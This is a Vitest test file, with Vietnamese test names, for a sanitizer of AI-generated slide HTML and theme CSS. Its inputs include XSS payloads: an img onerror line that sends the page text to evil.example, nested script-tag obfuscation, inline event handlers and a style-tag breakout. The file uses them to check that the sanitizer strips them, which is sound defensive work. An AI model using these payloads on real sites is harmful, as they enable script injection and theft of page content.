import { describe, expect, it } from "vitest";
import {
  readSlotTexts,
  replaceSlotText,
  sanitizeAiSlideHtml,
  sanitizeThemeCss,
} from "../src/ai-deck/sanitize.js";

describe("sanitizeAiSlideHtml", () => {
  it("bóc lớp <section class=slide> model tự bọc", () => {
    const out = sanitizeAiSlideHtml('<section class="slide cover"><h1>Tiêu đề</h1></section>');
    expect(out).not.toContain("<section");
    expect(out).toContain("<h1");
    expect(out).toContain("Tiêu đề");
  });

  it("xoá script, iframe và thuộc tính on*", () => {
    const out = sanitizeAiSlideHtml('<div onclick="steal()"><p>A</p><script>alert(1)</script><iframe src="x"></iframe></div>');
    expect(out).not.toMatch(/script|iframe|onclick|steal/);
    expect(out).toContain("A");
  });

  it.each([
    ["img không dấu cách", "<p>Xem <img/src=x/onerror=location='https://evil.example/?'+btoa(document.body.innerText)> ngay</p>"],
    ["div không dấu cách", "<div/onclick=alert(1)>x</div>"],
    ["script lồng trong chữ", "<p>a<scr<script>x</script>ipt>alert(1)</scr<script></script>ipt></p>"],
  ])("không để lọt thẻ trình duyệt hiểu mà parser coi là chữ (%s)", (_name, raw) => {
    const out = sanitizeAiSlideHtml(raw);
    expect(out).not.toMatch(/<img|<div\/|<script/iu);
    expect(sanitizeAiSlideHtml(out)).toBe(out);
    const edited = replaceSlotText(out, "t1", "sửa");
    expect(edited ?? out).not.toMatch(/<img|<div\/|<script/iu);
  });

  it("img chỉ giữ khi có data-img và luôn mất src", () => {
    const out = sanitizeAiSlideHtml('<img data-img alt="Heo đất" src="http://evil/x.png" style="width:300px"><img src="http://evil/y.png">');
    expect(out).toContain("data-img");
    expect(out).not.toContain("evil");
    expect((out.match(/<img/g) ?? []).length).toBe(1);
  });

  it("xoá url() và expression() trong style inline", () => {
    const out = sanitizeAiSlideHtml('<div style="color:red;background:url(http://x/a.png);width:expression(alert(1))"><p>B</p></div>');
    expect(out).toContain("color:red");
    expect(out).not.toMatch(/url\(|expression\(/);
  });

  it("gán data-slot theo thứ tự cho phần tử trực tiếp chứa chữ, không gán cho con của ô", () => {
    const out = sanitizeAiSlideHtml('<div><h2>Đề bài</h2><p>Tìm <b>x</b> biết \\(x^2 = 4\\)</p><ul><li>Một</li><li>Hai</li></ul></div>');
    expect(readSlotTexts(out)).toEqual([
      { slot: "t1", text: "Đề bài" },
      { slot: "t2", text: "Tìm x biết \\(x^2 = 4\\)" },
      { slot: "t3", text: "Một" },
      { slot: "t4", text: "Hai" },
    ]);
    expect(out).not.toMatch(/<b data-slot/);
  });

  it("chạy lại trên HTML đã lọc cho cùng kết quả", () => {
    const once = sanitizeAiSlideHtml("<h1>A</h1><p>B</p>");
    expect(sanitizeAiSlideHtml(once)).toBe(once);
  });
});

describe("replaceSlotText", () => {
  it("thay chữ một ô, escape thẻ và đổi xuống dòng thành <br>", () => {
    const html = sanitizeAiSlideHtml("<h1>Cũ</h1><p>Giữ nguyên</p>");
    const next = replaceSlotText(html, "t1", "Mới <b>đậm</b>\ndòng 2");
    expect(next).not.toBeNull();
    expect(next).toContain("Mới &lt;b&gt;đậm&lt;/b&gt;<br>dòng 2");
    expect(readSlotTexts(next!)[1]).toEqual({ slot: "t2", text: "Giữ nguyên" });
  });

  it("giữ nguyên công thức khi sửa", () => {
    const html = sanitizeAiSlideHtml("<p>A</p>");
    const next = replaceSlotText(html, "t1", "Ta có \\(\\frac{a}{b}\\)");
    expect(readSlotTexts(next!)[0]!.text).toBe("Ta có \\(\\frac{a}{b}\\)");
  });

  it("trả null khi không có ô", () => {
    expect(replaceSlotText(sanitizeAiSlideHtml("<p>A</p>"), "t9", "x")).toBeNull();
  });
});

describe("sanitizeThemeCss", () => {
  it("đưa @import Google Fonts lên đầu, xoá @import khác và url() ngoài", () => {
    const out = sanitizeThemeCss(
      ".a{color:red}\n@import url('https://evil.example/x.css');\n@import url('https://fonts.googleapis.com/css2?family=Lexend&display=swap');\n.b{background:url(http://x/y.png)} .c{background:url(data:image/png;base64,AAA)}",
    );
    expect(out.startsWith("@import url('https://fonts.googleapis.com/css2?family=Lexend&display=swap');")).toBe(true);
    expect(out).not.toContain("evil");
    expect(out).not.toContain("http://x/y.png");
    expect(out).toContain("data:image/png;base64,AAA");
  });

  it("giữ nguyên URL Google Fonts có dấu chấm phẩy bên trong và không để lại rác", () => {
    const url = "https://fonts.googleapis.com/css2?family=Lexend:wght@400;600;700&family=Nunito:wght@400;800&display=swap";
    const out = sanitizeThemeCss(`@import url('${url}'); :root{--p:#1e3a8a} .slide{padding:56px}`);
    expect(out.split("\n")[0]).toBe(`@import url('${url}');`);
    expect(out.split("\n")[1]).toBe(":root{--p:#1e3a8a} .slide{padding:56px}");
  });

  it("nhận cả @import dạng chuỗi không có url()", () => {
    const out = sanitizeThemeCss('@import "https://fonts.googleapis.com/css2?family=Lexend:wght@400;700&display=swap"; .a{color:red}');
    expect(out.startsWith("@import url('https://fonts.googleapis.com/css2?family=Lexend:wght@400;700&display=swap');")).toBe(true);
    expect(out).toContain(".a{color:red}");
  });

  it("không cho thoát khỏi thẻ style", () => {
    expect(sanitizeThemeCss(".a{color:red}</style><script>alert(1)</script>")).not.toMatch(/<\/style|<script/i);
  });
});
